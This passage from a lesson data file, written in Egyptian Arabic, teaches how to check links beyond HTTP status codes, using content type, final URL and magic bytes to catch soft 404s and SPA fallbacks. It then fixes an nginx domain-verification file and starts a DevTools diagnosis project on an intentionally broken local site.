          title: R`كل اللينكات 200 وواحد منهم ميت، وأداة التحقق من الدومين بتقول «الملف مش موجود»: الـ 200 مش دليل`,
          pre: ["web/Status codes", "nginx/SPA"],
          learn: R`تفحص رابط بأربع علامات بدل واحدة (الكود، والنوع، والعنوان الأخير، وأول بايتات)، وتفرّق بين 403 و 404 وصفحة خطأ بـ 200، وتخلّي ملف تحقق يشتغل على موقع SPA.`,
          out: R`نفس الرابط: [[200]] بس لوحده، و [[200 text/html …/404.html]] لما تسأل صح.`,
          desc: R`حاجتين في نفس الأسبوع.

**الأولى:** صفحة مراجع فيها ٥ لينكات، وسكربت بيفحصهم كل يوم: كله [[200]]. واحد كتبلك إن لينك «قايمة الأسعار PDF» بيفتح صفحة «مش موجودة».

**التانية:** خدمة إعلانات عايزة تتأكد إن الدومين بتاعك. حطيت الكود في [[<meta>]] في الصفحة الرئيسية زي ما قالوا، والرد: «فشل التحقق».

الاتنين نفس السبب: سيرفر بيقول 200 على حاجة مش عنده.`,
          example: R`curl -sL -r 0-99 -o body.tmp -w '%{http_code} %{content_type} %{url_effective}\n' "$url"
head -c 5 body.tmp
grep "VerifyBot" /var/log/nginx/access.log
curl -s "https://shop.test/k7Qm2x.txt"`,
          try: R`خد أي موقع معمول بـ React أو Vue واطلب منه [[/zz-كلام-عشوائي]] بـ [[curl -s -o /dev/null -w '%{http_code}']]. رجّع كام؟`,
          flag: "script",
          deep: {
            why: R`الكود بيقول «السيرفر رد»، مش «رد باللي طلبته». وأي أداة بتقف عند الكود هتفضل خضرا وانت بتخسر زوار.`,
            how: R`فيه طريقين بيوصلوا لـ 200 كدابة:

- **صفحة خطأ مكتوبة غلط** (اسمها soft 404): السيرفر بيحوّلك لـ [[/404.html]]، والصفحة دي نفسها موجودة، فكودها 200.
- **الـ SPA fallback:** [[try_files $uri /index.html]] بيرجّع الصفحة الرئيسية لأي مسار، عشان JavaScript يتصرف. مقصود ومفيد للناس، ومضلّل للأدوات.`,
            when: R`فحص لينكات، ملفات تحقق (إعلانات، شهادات، تطبيقات)، [[robots.txt]] و [[sitemap.xml]]، وقبل ما تقول «الصفحة دي موجودة» أو «مش موجودة».`,
            mistakes: R`تقول على 403 «ميت» (السيرفر رافضك إنت، ممكن يكون شغال للناس). تصلّح بلوك [[80]] وتنسى [[443]]. تمسح ملف التحقق بعد ما ينجح (بيعيدوا الفحص). وتنزّل ملف ٢ جيجا عشان تتأكد إنه موجود.`
          },
          teach: R`## المعمل

سيرفر واحد بموقعين. [[docs.localhost]] موقع مستندات قديم، و [[shop.localhost]] متجر SPA:

~~~js lab.mjs
import http from "node:http";

const HOME = "<!doctype html><title>المتجر</title><div id=root></div><script src=/app.js></script>";
const PDF = Buffer.concat([Buffer.from("%PDF-1.7\n"), Buffer.alloc(400_000, 32)]);

function old(url, req) {                                   // موقع مستندات قديم
  if (url === "/docs/guide.pdf") {
    const range = /bytes=(\d+)-(\d+)/.exec(req.headers.range ?? "");
    if (!range) return [200, { "content-type": "application/pdf" }, PDF];
    const [from, to] = [Number(range[1]), Number(range[2])];
    return [206, { "content-type": "application/pdf", "content-range": $__btbytes $__{from}-$__{to}/$__{PDF.length}$__bt }, PDF.subarray(from, to + 1)];
  }
  if (url === "/docs/") return [200, { "content-type": "text/html" }, "docs"];
  if (url === "/404.html") return [200, { "content-type": "text/html" }, "<!doctype html><h1>الصفحة مش موجودة</h1>"];
  if (url.startsWith("/docs/en/")) return [404, { "content-type": "text/html" }, "404"];
  return [302, { location: "/404.html" }, ""];
}

http.createServer((req, res) => {
  const isShop = req.headers.host.startsWith("shop.");
  const [status, headers, body] = isShop ? [200, { "content-type": "text/html" }, HOME] : old(req.url, req);
  res.writeHead(status, headers);
  res.end(body);
}).listen(4891, () => console.log("ready"));
~~~

~~~text links.txt
http://docs.localhost:4891/docs/guide.pdf
http://docs.localhost:4891/docs/price-list.pdf
http://docs.localhost:4891/docs/en/course/a1.html
http://shop.localhost:4891/terms
http://shop.localhost:4891/any-word-at-all
~~~

---

## الفحص اللي كان شغال

~~~bash
while read -r u; do echo "$(curl -s -o /dev/null -L -w '%{http_code}' "$u")  $u"; done < links.txt
~~~

~~~text
200  http://docs.localhost:4891/docs/guide.pdf
200  http://docs.localhost:4891/docs/price-list.pdf
404  http://docs.localhost:4891/docs/en/course/a1.html
200  http://shop.localhost:4891/terms
200  http://shop.localhost:4891/any-word-at-all
~~~

آخر سطر لينك أنا اخترعته. ده بيقول إن الـ 200 هنا معناها «مفيش معلومة».

---

## أربع علامات بدل واحدة

~~~bash look.sh
look() { curl -sL -r 0-99 -o body.tmp -w '%{http_code} %{content_type} %{url_effective}\n' "$1"; head -c 5 body.tmp | tr -d '\n'; echo; }
~~~

~~~text
206 application/pdf http://docs.localhost:4891/docs/guide.pdf
%PDF-
200 text/html http://docs.localhost:4891/404.html
<!doc
404 text/html http://docs.localhost:4891/docs/en/course/a1.html
404
200 text/html http://shop.localhost:4891/terms
<!doc
200 text/html http://shop.localhost:4891/any-word-at-all
<!doc
~~~

| العلامة | بتقول إيه | هنا |
|---|---|---|
| [[%{http_code}]] | السيرفر رد إزاي | التاني 200 |
| [[%{content_type}]] | نوع الرد | طلبت [[.pdf]] وجالي [[text/html]] ✗ |
| [[%{url_effective}]] | العنوان **الأخير** بعد كل التحويلات | بقى [[/404.html]] ✗ |
| [[head -c 5]] | أول بايتات في الملف | [[%PDF-]] للـ PDF، و [[PK]] للـ zip و docx |

و [[-r 0-99]] بيطلب أول ١٠٠ بايت بس. السيرفر اللي بيفهمها بيرد [[206]] (جزء من الملف). الفرق على نفس الـ PDF:

~~~text
من غير -r      200 400009
-r 0-2000      206 2001
~~~

يعني تتأكد من فيديو ٢ جيجا بـ ٢ كيلو. ولو السيرفر رد [[200]]، يبقى تجاهل الطلب وبعت الملف كله: مش غلط، بس حط [[--max-time]].

---

## الـ 404 الحقيقي: اتمسح ولا اتنقل؟

[[/docs/en/course/a1.html]] رجّع 404 بجد. قبل ما تشيله:

1. الصفحة الرئيسية لنفس الموقع بترجّع 200؟ يبقى الموقع شغال ومش حاجبك. (لو كله 403، ده حجب: درس «curl رجّع 403 للينك سليم» في تاب bash.)
2. اطلع بالمسار خطوة خطوة: [[/docs/en/]] ثم [[/docs/]]. أول واحد بيرجّع 200 هو آخر حتة لسه صح.
3. دوّر على **عنوان** الصفحة، مش الرابط. المواقع بتغيّر اسم فولدر، والعنوان بيفضل.

| الكود | معناه | تعمل إيه |
|---|---|---|
| 403 | رافضني أنا | جرّب متصفح. اللينك غالبًا سليم |
| 404 | المسار مش موجود | دوّر على العنوان |
| 200 والنوع غلط | صفحة خطأ مستخبية | عامله زي 404 |

---

## التانية: أداة التحقق

المعمل هنا nginx حقيقي فيه المتجر، على HTTP و HTTPS. اعمل فولدر فاضي، وجواه [[site/index.html]] فيه سطر واحد (صفحة SPA عادية، وفيها الـ [[<meta>]] اللي طلبوه):

~~~html site/index.html
<!doctype html><title>المتجر</title><meta name="site-verification" content="k7Qm2x"><div id="root"></div>
~~~

~~~nginx shop.conf
server {
  listen 80;
  root /usr/share/nginx/html;
  location / { try_files $uri /index.html; }
}
server {
  listen 443 ssl;
  ssl_certificate     /lab/shop.crt;
  ssl_certificate_key /lab/shop.key;
  root /usr/share/nginx/html;
  location / { try_files $uri /index.html; }
}
~~~

~~~bash up.sh (Git Bash على ويندوز، و Docker شغال)
export MSYS_NO_PATHCONV=1
openssl req -x509 -newkey rsa:2048 -nodes -days 2 -subj /CN=shop.localhost -keyout shop.key -out shop.crt 2>/dev/null
docker run -d --name shop-lab -p 8080:80 -p 8443:443 -v "$(pwd -W):/lab" -v "$(pwd -W)/site:/usr/share/nginx/html" \
  -v "$(pwd -W)/shop.conf:/etc/nginx/conf.d/default.conf" nginx:1.27-alpine
~~~

- [[openssl req -x509 …]] بيعمل شهادة تجربة صالحة يومين. المتصفح مش هيثق فيها، عشان كده الفحص بـ [[curl -k]].
- على لينكس والماك: [[$PWD]] مكان [[$(pwd -W)]]، ومن غير سطر [[export]] (ده لـ Git Bash بس، عشان ميغيّرش شكل المسارات). المعمل هنا اتجرّب على ويندوز بس.
- الموقع على [[http://shop.localhost:8080]] و [[https://shop.localhost:8443]]. واللي مكتوب تحت [[shop.test]] هو نفسه.
- بعد كل تعديل في [[shop.conf]]: [[docker exec shop-lab nginx -s reload]]. ولما تخلّص: [[docker rm -f shop-lab]].

**١. اسأل السيرفر الأداة طلبت إيه،** ومتخمّنش. في المعمل إحنا اللي بنلعب دور الأداة، بـ [[-A]] اللي بيكتب اسمها:

~~~bash
curl -s -A "VerifyBot/1.0" -o /dev/null http://shop.localhost:8080/k7Qm2x.txt
~~~

وده اللي اتكتب في اللوج:

~~~text grep k7Qm2x /var/log/nginx/access.log
172.17.0.1 - - [24/Dec/2026:12:57:59 +0000] "GET /k7Qm2x.txt HTTP/1.1" 200 112 "-" "VerifyBot/1.0" "-"
~~~

(في الكونتينر الرسمي بتاع nginx، زي معملنا، اللوج بيطلع بـ [[docker logs shop-lab]]، مش من الملف.)

هي مبصّتش على الـ [[<meta>]] أصلًا. طلبت **ملف** اسمه الكود، وخدت 200. طب ليه فشلت؟

**٢. اطلب نفس الطلب:**

~~~text curl -sI https://shop.test/k7Qm2x.txt
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 112
~~~

١١٢ بايت: نفس حجم [[index.html]]. ده الـ SPA fallback.

**٣. location للملف ده بس:**

~~~nginx
location = /k7Qm2x.txt { default_type text/plain; return 200 "k7Qm2x"; }
~~~

[[=]] يعني المسار ده بالحرف، وبتكسب على [[location /]]. و [[default_type]] عشان النوع يبقى نص. أو حط ملف حقيقي في الـ root: [[$uri]] هتلاقيه قبل الـ fallback.

**٤. الفخ:** حطيته في بلوك [[listen 80]]، وعملت reload، وجرّبت الاتنين:

~~~text بعد التعديل في بلوك 80 بس
http    k7Qm2x  [200 text/plain]
https   <!doctype html><title>المتجر</title>…  [200 text/html]
~~~

كل بلوك [[server]] ليه الـ locations بتاعته. زوّدت نفس السطر في [[listen 443]]:

~~~text
http    k7Qm2x  [200 text/plain]
https   k7Qm2x  [200 text/plain]
~~~

جرّب كمان [[www]] لو عندك، وسيب الملف بعد ما التحقق ينجح.

**المنع:** سكربت الفحص يكتب **النوع المتوقع** جنب كل رابط. ده التمرين التاني.`,
          lines: [
            R`امشي ورا التحويلات، هات ١٠٠ بايت بس، واطبع الكود والنوع والعنوان الأخير.`,
            R`أول ٥ حروف من الرد: النوع الحقيقي مهما الـ header قال.`,
            R`الأداة الغريبة طلبت إيه بالظبط؟ الإجابة في اللوج.`,
            R`المفروض يطبع الكود لوحده. لو طلع HTML، ده الـ fallback.`,
          ],
          sol: R`غالبًا [[200]]. ده مش عيب في الموقع: صفحة «مش موجودة» بترسمها JavaScript بعدها.

بس معناه إن السؤال «الصفحة دي موجودة؟» لازم يتسأل بطريقة تانية: محتوى الصفحة، أو [[sitemap.xml]]، أو الكود نفسه.

اتشغّل على Node 24 و [[nginx:1.27-alpine]] و curl في Git Bash. (الـ 443 في المعمل بشهادة معمولة باليد، فكان فيه [[-k]].)`,
          practice: [
            { lvl: 'سريع', t: R`**اقرا وتوقّع:** ٤ ردود من [[look.sh]]. مين سليم، ومين ميت، ومين محتاج متصفح؟

~~~text
أ) 200 application/zip  https://files.test/kit.zip          PK
ب) 200 text/html        https://files.test/login?next=…     <!doc
ج) 403 text/html        https://gov.test/form.pdf           <html
د) 200 application/pdf  https://files.test/cv.pdf           <!doc
~~~`, done: R`حكم وسبب لكل واحد، و (د) مش سليم.`, sol: R`- **أ** سليم: النوع وأول حرفين متفقين.
- **ب** الملف موجود بس ورا تسجيل دخول. العنوان الأخير هو اللي قال.
- **ج** مش ميت: السيرفر رافض curl. افتحه في متصفح.
- **د** ميت أو بايظ: الـ header بيقول PDF، والمحتوى HTML. السيرفر بيحدد النوع من **امتداد** الرابط ومبعتش الملف. عشان كده أول بايتات أصدق من الـ header.` },
            { lvl: 'تطبيق', t: R`**أداة:** سكربت بياخد ملف فيه «النوع المتوقع ثم الرابط»، وبيقول ✓ أو ✗ **ومعاها السبب**، وبيخرج بـ 1 لو فيه مشكلة.`, done: R`على لينكات المعمل: قايمة الأسعار اتمسكت بسبب النوع، والـ 404 اتمسك بالكود.`, sol: R`~~~bash check-links.sh
# الاستعمال: bash check-links.sh links.txt      كل سطر: النوع المتوقع ثم الرابط
bad=0; body=$(mktemp); trap 'rm -f "$body"' EXIT
while read -r want url; do
  read -r code final type < <(curl -sL --max-time 20 -r 0-999 -o "$body" -w '%{http_code} %{url_effective} %{content_type}\n' "$url" | tr -d '\r')
  why=""
  case $code in 200|206) ;; 403) why="ممنوع: افتحه في متصفح قبل ما تحكم" ;; *) why="كود $code" ;; esac
  [ -z "$why" ] && [[ $type != "$want"* ]] && why="النوع $__{type%%;*} مش $want"
  [ -z "$why" ] && [ "$final" != "$url" ] && why="اتحوّل لـ $final"
  if [ -n "$why" ]; then bad=$((bad + 1)); echo "✗ $url  ($why)"; else echo "✓ $url"; fi
done < "$1"
echo "مشاكل: $bad"; [ "$bad" -eq 0 ]
~~~

~~~text want.txt
application/pdf http://docs.localhost:4891/docs/guide.pdf
application/pdf http://docs.localhost:4891/docs/price-list.pdf
text/html http://docs.localhost:4891/docs/en/course/a1.html
text/html http://shop.localhost:4891/terms
~~~

~~~text bash check-links.sh want.txt
✓ http://docs.localhost:4891/docs/guide.pdf
✗ http://docs.localhost:4891/docs/price-list.pdf  (النوع text/html مش application/pdf)
✗ http://docs.localhost:4891/docs/en/course/a1.html  (كود 404)
✓ http://shop.localhost:4891/terms
مشاكل: 2
exit=1
~~~

- [[content_type]] **في الآخر**: ممكن يبقى فيه مسافة ([[text/html; charset=utf-8]])، و [[read]] بيدّي آخر متغير كل اللي فاضل.
- [[tr -d '\r']]: curl بتاع ويندوز بيكتب [[\r\n]]، ومن غيرها العنوان الأخير عمره ما هيساوي الأصلي. وقعت فيها: كل اللينكات طلعت «اتحوّل».
- [[bad]] بتزيد جوه الـ [[while]] وتفضل، لأن الملف داخل بـ [[< "$1"]] مش بـ pipe.` },
            { lvl: 'تحدي', t: R`**صفحة الشروط موجودة ولا لأ؟** السكربت قال ✓ على [[/terms]] في متجر الـ SPA، وإنت عارف إنه بيقول 200 لأي حاجة. اكتب فحص يكشف ده من غير ما تعرف شكل الصفحة. وبعدين قول: لو الفحص قال ✗، هل ده يثبت إن الصفحة مش موجودة؟`, done: R`✗ على [[/terms]] و ✓ على الـ PDF، ومعاهم إجابة السؤال التاني.`, sol: R`~~~bash same-as-junk.sh
# لو رابط اخترعته بيرجّع نفس الصفحة بالحرف، يبقى الـ 200 مش دليل
url=$1; origin=$(printf %s "$url" | cut -d/ -f1-3)
real=$(curl -sL "$url" | sha256sum); junk=$(curl -sL "$origin/zz-$RANDOM-$RANDOM" | sha256sum)
if [ "$real" = "$junk" ]; then echo "✗ $url زي أي رابط مخترع"; exit 1; fi
echo "✓ $url ليه محتوى خاص بيه"
~~~

~~~text
✗ http://shop.localhost:4891/terms زي أي رابط مخترع
✓ http://docs.localhost:4891/docs/guide.pdf ليه محتوى خاص بيه
~~~

الفكرة: اعمل **مقارنة بالعشوائي**. لو رابط مخترع بيدّي نفس الهاش بالظبط، الرد مبيقولش حاجة عن رابطك.

**ولأ، ✗ مش إثبات إنها مش موجودة.** معناها «HTML السيرفر مش هيقولك». مكان الإجابة في SPA:

1. افتحها في متصفح (أو Playwright) واقرا اللي اترسم.
2. دوّر على المسار في كود الموقع: [[grep -rn '"/terms"' src/]].
3. ولو كود الموقع مش عندك على الجهاز، ده سبب كفاية إنك متقولش «مش موجودة». قول «مش لاقيها في الريبوهات اللي عندي»، ودوّر في الباقي ([[gh api]] بيقرا ملفات ريبو من غير ما تنزّله، تاب git).

«مش لاقيه» و «مش موجود» جملتين مختلفتين.` },
          ],
          ref: [
            { t: "Google: Soft 404 errors", url: "https://developers.google.com/search/docs/crawling-indexing/troubleshoot-crawling-errors" },
            { t: "MDN: HTTP range requests", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Range_requests" },
            { t: "curl: --write-out", url: "https://curl.se/docs/manpage.html#-w" },
            { t: "nginx: location", url: "https://nginx.org/en/docs/http/ngx_http_core_module.html#location" },
          ],
          ci: [
            { os: ["ubuntu", "macos", "windows"], sh: "node", run: R`import http from "node:http";
const server = http.createServer((req, res) => {
  if (req.url === "/404.html") { res.writeHead(200, { "content-type": "text/html" }); return res.end("not here"); }
  res.writeHead(302, { location: "/404.html" }); res.end();
}).listen(0, async () => {
  const res = await fetch($__bthttp://localhost:$__{server.address().port}/price-list.pdf$__bt);
  console.log(res.status, res.headers.get("content-type"), new URL(res.url).pathname, res.redirected);
  server.close();
});`, expect: ["200 text/html /404.html true"] },
          ],
        },
        {
          cmd: "مشروع تشخيص موقع بطيء ومكسور",
          title: "ابني موقع فيه ٨ أخطاء بإيدك وشخّصها بـ DevTools واحدة واحدة: LCP من ٢٤٠٠ لـ ٨٩٦ms، و CLS من ٠٫٤٧ لصفر، و INP من ٣١٢ لـ ٢٤ms",
          desc: R`مشروع كامل بيجمع التاب كله: بتبني موقع صغير لمخبز (اسمه مخترع) **فيه أخطاء متعمّدة** من اللي بتتقابل في مواقع حقيقية، وبتشخّصه زي ما هتشخّص موقع زبون بيقول «الموقع بطيء، وبيتنطط، والزرار بيعلّق، والـ modal تحت الـ menu، وعلى الموبايل فيه سكرول جانبي، وبعد شوية بيتقل». الأخطاء: صورة hero من غير مقاس (CLS)، وخط في ملف CSS بطيء بيمنع الرسم، و z-index بيخسر عشان [[transform]] على الأب، وعنصر أعرض من الشاشة على الموبايل، و memory leak من listener، و [[fetch]] لـ [[http://]] من صفحة https (mixed content)، وسكربت inline ضد الـ CSP، و handler تقيل (INP).

الترتيب اللي بتمشي بيه: **Console الأول** (٢ أخطاء أمان بالنص وبيقولوا السبب)، وبعدين **Network** (مين بطيء ومين اتمنع)، وبعدين **الأرقام** (FCP و LCP و CLS و INP بسطور [[PerformanceObserver]])، وبعدين **Elements** (الـ z-index)، و **Device Toolbar** (الـ overflow)، و **Memory** (الـ leak). وكل تصليح بتقيس بعده. وفي الآخر سكربتين بيمنعوا الأخطاء دي ترجع: [[lint.mjs]] من غير متصفح، و [[check.mjs]] بـ Chrome و DevTools Protocol بيطبع PASS/FAIL ويخرج بـ [[1]]. الأرقام الحقيقية من المعمل (Chrome 156): FCP **١٥٨٤ ← ١٩٦ms**، و LCP **٢٤٠٠ ← ٨٩٦ms**، و CLS **٠٫٤٦٧٦ ← ٠**، و INP **٣١٢ ← ٢٤ms**، و DOM nodes بعد ٣٠ فتحة **+٦٣٠ ← +٠**.`,
          example: R`openssl req -x509 -newkey rsa:2048 -nodes -keyout key.pem -out cert.pem -days 7 -subj "/CN=shop.test" -addext "subjectAltName=DNS:shop.test,DNS:cdn.test"
node server.mjs
chrome --user-data-dir="$HOME/shop-lab-profile" --host-resolver-rules="MAP *.test 127.0.0.1" --ignore-certificate-errors https://shop.test:8443/broken/
node lint.mjs site/broken
node measure.mjs broken
node check.mjs broken || echo "not ready"
node check.mjs fixed && echo "ship it"`,
          lines: [
            R`شهادة self-signed صالحة ٧ أيام للاسمين [[shop.test]] و [[cdn.test]] ([[subjectAltName]] هو اللي المتصفح بيقراه، مش [[CN]]). [[-nodes]] من غير باسورد على المفتاح. في Git Bash على ويندوز حط قبلها [[MSYS_NO_PATHCONV=1]]: من غيرها Git Bash بيحوّل [[/CN=shop.test]] لمسار ويقع بـ [[subject name is expected to be in the format /type0=value0...]] (اتقابل في المعمل).`,
            R`السيرفر (في الشرح): https على [[8443]] للموقع، و http على [[8080]] لـ «CDN» قديم، وأي رابط بيبدأ بـ [[/slow/]] بيتأخر (١٥٠٠ms للـ CSS و ٨٠٠ms للباقي) عشان نقلّد سيرفر بعيد.`,
            R`Chrome بـ profile لوحده ([[--user-data-dir]]: من غيره لو Chrome مفتوح الـ flags بتتجاهل)، و [[--host-resolver-rules]] بيودّي أي [[*.test]] لجهازك (بدل ما تعدّل [[hosts]] وانت أدمن)، و [[--ignore-certificate-errors]] عشان الشهادة بتاعتك (للمعمل بس). على ويندوز: [[& "$env:ProgramFiles\Google\Chrome\Application\chrome.exe" --user-data-dir="$env:TEMP\shop-lab" ...]]، وعلى لينكس [[google-chrome]]، وعلى الماك [[open -na "Google Chrome" --args ...]]. اتجرّبت الـ flags دي بـ [[--headless=new --dump-dom]] ورجعت الصفحة.`,
            R`فحص سريع من غير متصفح (في الشرح): بيدوّر في الـ HTML والـ CSS والـ JS على الأنماط اللي سببت الأخطاء (img من غير مقاس، و lazy على أول صورة، و inline script، و [[http://]]، و [[106vw]]، و listener من غير remove). على النسخة المكسورة طلّع ٩ مشاكل وخرج بـ [[1]].`,
            R`القياس الكامل: نفس [[check.mjs]] (في الشرح) بس بيطبع التفاصيل بدل PASS/FAIL: الـ shifts وعناصرها، وأحداث الضغطة، ومستطيل الـ modal، والـ heap قبل وبعد، وعدد الـ detached من الـ heap snapshot (الجزء ده بالكود في الخطوة ٩). ده نفس اللي بتعمله بإيدك في DevTools، بس في ثواني وبنفس الطريقة كل مرة.`,
            R`[[check.mjs]] بيحوّل القياسات لـ ٧ فحوصات PASS/FAIL ويخرج بـ [[1]] لو أي واحد وقع، فـ [[||]] بيطبع «not ready». ده اللي تحطه في CI قبل النشر.`,
            R`نفس الفحص على النسخة المتصلّحة: الـ ٧ PASS، وخرج بـ [[0]]، فـ [[&&]] طبع «ship it».`,
          ],
          try: R`ابني المعمل خطوة خطوة زي الشرح: الشهادة، والسيرفر، والنسخة المكسورة (٣ ملفات). افتحها في Chrome بالـ flags وامشي على الخطوات من ١ لـ ٧ وانت مش بتبص على التصليح: اكتب كل مشكلة لقيتها، وأنهي أداة لقيتها، والرقم قبل. وبعدين صلّح واحدة واحدة واكتب الرقم بعد. وفي الآخر شغّل [[check.mjs]] على نسختك.`,
          deep: {
            why: R`الزبون عمره ما هيقولك «CLS عالي». هيقول «الموقع بيتنطط» و «الزرار مش بيرد» و «بيتقل». الشغل الحقيقي هو إنك تحوّل الشكوى لرقم، والرقم لعنصر أو سطر، والسطر لتصليح، والتصليح لرقم جديد. والمشروع ده بيدرّبك على الترتيب ده على موقع انت عارف أخطاؤه، فلما تقابل موقع حقيقي متعرفش أخطاؤه، الطريقة نفسها هتلاقيها.`,
            how: R`كل خطأ هنا بيظهر في أداة معيّنة: الأمان (CSP و mixed content) Console بيكتبه بالنص والسبب، فبيتشاف الأول ومن غير أي قياس. البطء (خط بيمنع الرسم، وصورة ١٫٨ ميجا) بيبان في Network كعمود طويل في الـ Waterfall وفي FCP و LCP. الحركة (CLS) بيبان في [[layout-shift]] ومعاه العناصر. الرد على الضغط (INP) في [[event]] entries ومعاه وقت الـ handler. الـ z-index بيبان في Elements و Computed ([[transform]] على الأب بيعمل stacking context جديد وكمان containing block للـ [[position: fixed]]). الـ overflow بـ [[getBoundingClientRect]] على عرض ٣٦٠. والـ leak في Memory و Performance monitor. و [[check.mjs]] بيعمل نفس الأسئلة دي من DevTools Protocol: [[Log.entryAdded]] للـ Console، و [[PerformanceObserver]] للأرقام، و [[elementFromPoint]] للـ z-index، و [[HeapProfiler]] و [[Performance.getMetrics]] للذاكرة.`,
            when: R`أي موقع زبون أو موقعك قبل ما تسلّمه، وبعد أي redesign، ولما حد يبعت شكوى. و [[check.mjs]] بعد التسليم في CI على كل push. وكل خطوة هنا ليها درس في التاب لو عايز تتعمق: «قراءة الأخطاء»، و «Mixed content و HTTPS»، و «Content Security Policy»، و «Network»، و «Core Web Vitals (LCP/INP)»، و «صيغ الصور WebP و AVIF»، و «Elements»، و «Device Toolbar»، و «Memory و heap snapshot».`,
            mistakes: R`تبدأ تصلّح أول حاجة شفتها قبل ما تجمع كل الأعراض (هتصلّح عرض وتسيب السبب). تقيس مرة واحدة (LCP في المعمل اتراوح بين ٢٤٠٠ و ٢٥٧٢ms لنفس النسخة). تقيس على عرض ديسكتوب بس (على ٤١٢ عنصر الـ LCP كان صورة كارت مش الـ hero). تصلّح الـ overflow بـ [[overflow-x: hidden]] على [[html, body]] (بيكسر الـ sticky: اتقاس في تمارين درس «Elements»). تحط [[z-index: 99999]] بدل ما تفهم الـ stacking context. تحط [[unsafe-inline]] عشان CSP يسكت. أو تصلّح ٥ حاجات مرة واحدة فمتعرفش أنهي واحدة عملت الفرق.`
          },
          teach: R`## الصورة الكبيرة

**بنبني إيه:** موقع صفحة واحدة لمخبز مخترع اسمه «مخبز السنبلة»: header فيه زرار السلة، وصورة hero، وعنوان، وشريط عرض، وكارتين منتجات (كل كارت فيه «ضيف للسلة» و «التفاصيل» اللي بيفتح modal فيه معرض)، وسطر «المخزون» بيتجاب من API.

**لمين:** ليك انت كمتدرّب. الموقع معمول **مكسور قصد** بـ ٨ أخطاء، وبعدين نسخة متصلّحة، وأداتين فحص.

~~~text الأجزاء وإزاي البيانات بتمشي
 Chrome (DevTools)                      server.mjs (Node 24)
 ┌───────────────────────┐   https    ┌──────────────────────────────┐
 │ https://shop.test:8443│ ─────────▶ │ :8443  static من site/       │
 │   /broken/  /fixed/   │            │        /slow/* بيتأخر         │
 │                       │            │        CSP: script-src 'self' │
 │   fetch stock ────────┼── http ──▶ │ :8080  «CDN» قديم (http بس)  │
 └───────────┬───────────┘            │ :8099  لوج الطلبات            │
             │ DevTools Protocol      └──────────────────────────────┘
 ┌───────────┴───────────┐
 │ measure.mjs / check.mjs│  (playwright-core + Chrome المتسطّب)
 └───────────────────────┘
~~~

---

## ليه الأدوات دي تحديدًا؟

| الحاجة | اخترنا | البدايل | ليه ده هنا | إمتى البديل |
|---|---|---|---|---|
| السيرفر | [[node:https]] و [[node:http]] من غير مكتبات | Express، أو nginx، أو [[npx serve]] | ٢١ سطر، وبنتحكم في التأخير والـ headers لكل رابط | nginx لو عايز تقلّد الإنتاج بالظبط |
| HTTPS محلي | [[openssl req -x509]] | mkcert (بيعمل شهادة المتصفح بيثق فيها) | openssl موجود في Git Bash ولينكس والماك، ومش محتاج تسطيب | mkcert لو هتشتغل محلي كتير ومش عايز [[--ignore-certificate-errors]] |
| أسامي وهمية | [[--host-resolver-rules]] | ملف [[hosts]] | مش محتاج أدمن، وبيأثر على Chrome ده بس | [[hosts]] لو أدوات تانية (curl) محتاجة الاسم |
| اسم الـ «CDN» | [[cdn.test]] مش [[127.0.0.1]] | [[localhost:8080]] | [[http://127.0.0.1]] مش بيتحسب mixed content (اتجرّب)، فالخطأ مكانش هيبان | — |
| القياس الأوتوماتيك | [[playwright-core]] بـ [[channel: "chrome"]] | Puppeteer، أو Lighthouse CI | مبينزّلش متصفح (بيستخدم Chrome المتسطّب)، وفيه CDP session للـ heap والـ metrics | Lighthouse CI لو عايز التقرير الكامل والدرجات |
| الأرقام | [[PerformanceObserver]] بإيدنا | مكتبة [[web-vitals]] | من غير مكتبات، وبنشوف العنصر والـ handler | [[web-vitals]] في موقع حقيقي بيبعت أرقام اليوزرز |

---

## الهيكل

~~~text
shop-lab/
├── key.pem, cert.pem        الشهادة المحلية
├── server.mjs               السيرفر (٣ بورتات)
├── lint.mjs                 فحص من غير متصفح
├── measure.mjs              بيقيس كل حاجة ويطبعها
├── check.mjs                ٧ فحوصات PASS/FAIL و exit code
└── site/
    ├── fonts.css            @font-face من غير font-display (بيتجاب من /slow/)
    ├── fonts/brand.ttf      خط عربي (أي ملف ttf عندك)
    ├── img/                 hero.png و hero.jpg و hero.webp و hero.avif و card.jpg
    ├── api/stock.json       المخزون على نفس الموقع (للنسخة المتصلّحة)
    ├── broken/              index.html و style.css و app.js
    └── fixed/               index.html و style.css و boot.js و app.js
~~~

الصور اتعملت بـ sharp (درس «صيغ الصور WebP و AVIF»)، والخط نسخة من خط عربي TTF عندي (٨٩٨ كيلو)، وأي خط عندك ينفع.

---

## الخطوة ٠: ابني المعمل

~~~javascript server.mjs
import https from "node:https"; import http from "node:http"; import fs from "node:fs"; import path from "node:path";
const root = path.resolve("site");
const types = { ".html": "text/html; charset=utf-8", ".css": "text/css", ".js": "text/javascript", ".png": "image/png", ".jpg": "image/jpeg", ".webp": "image/webp", ".avif": "image/avif", ".ttf": "font/ttf", ".json": "application/json" };
const log = [];
function serve(req, res) {
  const u = new URL(req.url, "https://x");
  let p = u.pathname, delay = 0;
  if (p.startsWith("/slow/")) { p = p.slice(5); delay = p.endsWith(".css") ? 1500 : 800; }
  if (p.endsWith("/")) p += "index.html";
  log.push(req.method + " " + req.url + " accept=" + (req.headers.accept || ""));
  const file = path.join(root, p);
  if (!file.startsWith(root) || !fs.existsSync(file)) { res.writeHead(404, { "content-type": "text/plain" }); return res.end("not found"); }
  const h = { "content-type": types[path.extname(file)] || "application/octet-stream", "cache-control": "no-store" };
  if (p.endsWith(".html")) h["content-security-policy"] = "script-src 'self'";
  setTimeout(() => { res.writeHead(200, h); fs.createReadStream(file).pipe(res); }, delay);
}
https.createServer({ key: fs.readFileSync("key.pem"), cert: fs.readFileSync("cert.pem") }, serve).listen(8443, "127.0.0.1");
http.createServer((req, res) => { res.writeHead(200, { "content-type": "application/json", "access-control-allow-origin": "*" }); res.end('{"bread":12,"croissant":0}'); }).listen(8080, "127.0.0.1");
http.createServer((req, res) => { res.end(log.join("\n")); }).listen(8099, "127.0.0.1");
~~~

- [[/slow/]]: أي رابط بيبدأ بيها بيتخدم من نفس الملف بعد تأخير، عشان نقلّد سيرفر بعيد أو ملف تقيل.
- [[!file.startsWith(root)]]: يمنع [[../]] يطلع بره [[site/]].
- [[cache-control: no-store]]: كل ريفريش يجيب من جديد، فالقياسات متتأثرش بالكاش.
